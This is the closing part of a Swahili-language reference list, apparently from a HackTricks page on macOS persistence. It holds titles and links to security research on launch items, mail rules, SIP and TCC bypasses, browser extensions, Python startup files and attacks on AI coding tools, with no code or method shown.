- [34] [Nje ya LaunchAgents za zamani nzuri - 23 - emond, Daemon ya Kufuatilia Matukio](https://theevilbit.github.io/beyond/beyond_0023/)
- [35] [Nje ya LaunchAgents za zamani nzuri - 29 - amstoold](https://theevilbit.github.io/beyond/beyond_0029/)
- [36] [Nje ya LaunchAgents za zamani nzuri - 15 - xsanctl](https://theevilbit.github.io/beyond/beyond_0015/)
- [37] [Nje ya LaunchAgents za zamani nzuri - 10 - Faili za hati za programu](https://theevilbit.github.io/beyond/beyond_0010/)
- [38] [Nje ya LaunchAgents za zamani nzuri - 32 - Programu-jalizi za Vigae vya Dock](https://theevilbit.github.io/beyond/beyond_0032/)
- [39] [Nje ya LaunchAgents za zamani nzuri - 33 - Wijeti](https://theevilbit.github.io/beyond/beyond_0033/)
- [40] [Nje ya LaunchAgents za zamani nzuri - 34 - Kazi za kuwasha za launchd](https://theevilbit.github.io/beyond/beyond_0034/)
- [41] [Nje ya LaunchAgents za zamani nzuri - 35 - Kudumu kupitia NVRAM (apple-trusted-trampoline)](https://theevilbit.github.io/beyond/beyond_0035/)
- [42] [Kutumia barua pepe kwa ajili ya kudumu kwenye OS X (n00py)](https://www.n00py.io/2016/10/using-email-for-persistence-on-os-x/)
- [43] [Marekebisho ya Kutiliwa Shaka ya Plist ya Kanuni ya Apple Mail (Elastic)](https://www.elastic.co/guide/en/security/current/suspicious-apple-mail-rule-plist-modification.html)
- [44] [Wasifu Hasidi - Mojawapo ya Vitisho Vikubwa Zaidi kwa Mac (Jamf)](https://www.jamf.com/blog/malicious-profiles-come/)
- [45] [Sanaa ya Programu Hasidi za Mac Juz. 1 - Sura ya 0x2 Kudumu (dyld)](https://taomm.org/PDFs/vol1/CH%200x02%20Persistence.pdf)
- [46] [Kuchanganua CVE-2024-44243, njia ya kukwepa SIP ya macOS kupitia viendelezi vya kernel (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/01/13/analyzing-cve-2024-44243-a-macos-system-integrity-protection-bypass-through-kernel-extensions/)
- [47] [Utekelezaji wa Msimbo wa Mbali (RCE) na Uporaji wa Tokeni za API kupitia Faili za Mradi za Claude Code (CVE-2025-59536, Check Point)](https://research.checkpoint.com/2026/rce-and-api-token-exfiltration-through-claude-code-project-files-cve-2025-59536/)
- [48] [Udhaifu Mpya katika GitHub Copilot na Cursor - Mlango wa Nyuma katika Faili ya Rules (Pillar Security)](https://www.pillar.security/blog/new-vulnerability-in-github-copilot-and-cursor-how-hackers-can-weaponize-code-agents)
- [49] [Chrome - Mbinu Mbadala za Usakinishaji (Viendelezi vya Nje)](https://developer.chrome.com/docs/extensions/how-to/distribute/install-extensions)
- [50] [Ondoa ExtensionInstallForcelist katika Chrome kwenye Mac (macsecurity.net)](https://macsecurity.net/view/492-extensioninstallforcelist-chrome-policy-mac)
- [51] [Kuhusu Kuandika Programu-jalizi za Sudo (sigma-star)](https://blog.sigma-star.io/2025/07/on-writing-sudo-plugins/)
- [52] [Unyonyaji wa Mac kwa Mbali kupitia Miundo Maalum ya URL (Objective-See)](https://objective-see.org/blog/blog_0x38.html)
- [53] [Mbinu mbili za kudumu kwenye macOS zinazotumia vibaya programu-jalizi (codecolorist)](https://codecolor.ist/2019/11/21/two-macos-persistence-tricks-abusing-plugins/)
- [54] [Mfano mdogo wa CoreMediaIO DAL (johnboiles)](https://github.com/johnboiles/coremediaio-dal-minimal-example)
- [55] [Sploitlight: Kuchanganua udhaifu wa macOS TCC unaotegemea Spotlight (Microsoft)](https://www.microsoft.com/en-us/security/blog/2025/07/28/sploitlight-analyzing-a-spotlight-based-macos-tcc-vulnerability/)
- [56] [Hati za moduli ya Python `site` (.pth / usercustomize / sitecustomize)](https://docs.python.org/3/library/site.html)
- [57] [Kutoka Spotlight hadi Apple Intelligence — Kutumia vibaya dosari ya siku sifuri ili kuiba data inayowezesha AI ya macOS](https://objective-see.org/blog/blog_0x81.html)
- [58] [PEP 829 — Faili za usanidi wa uanzishaji wa vifurushi](https://peps.python.org/pep-0829/)
- [59] [Hati za Python 3.15 `site` — sehemu za kuingilia wakati wa uanzishaji](https://docs.python.org/3.15/library/site.html)
- [60] [autorun-audit — PEP 829 na faili za `.start`](https://github.com/ag3ntsc4rn/autorun-audit)

{{#include ../banners/hacktricks-training.md}}
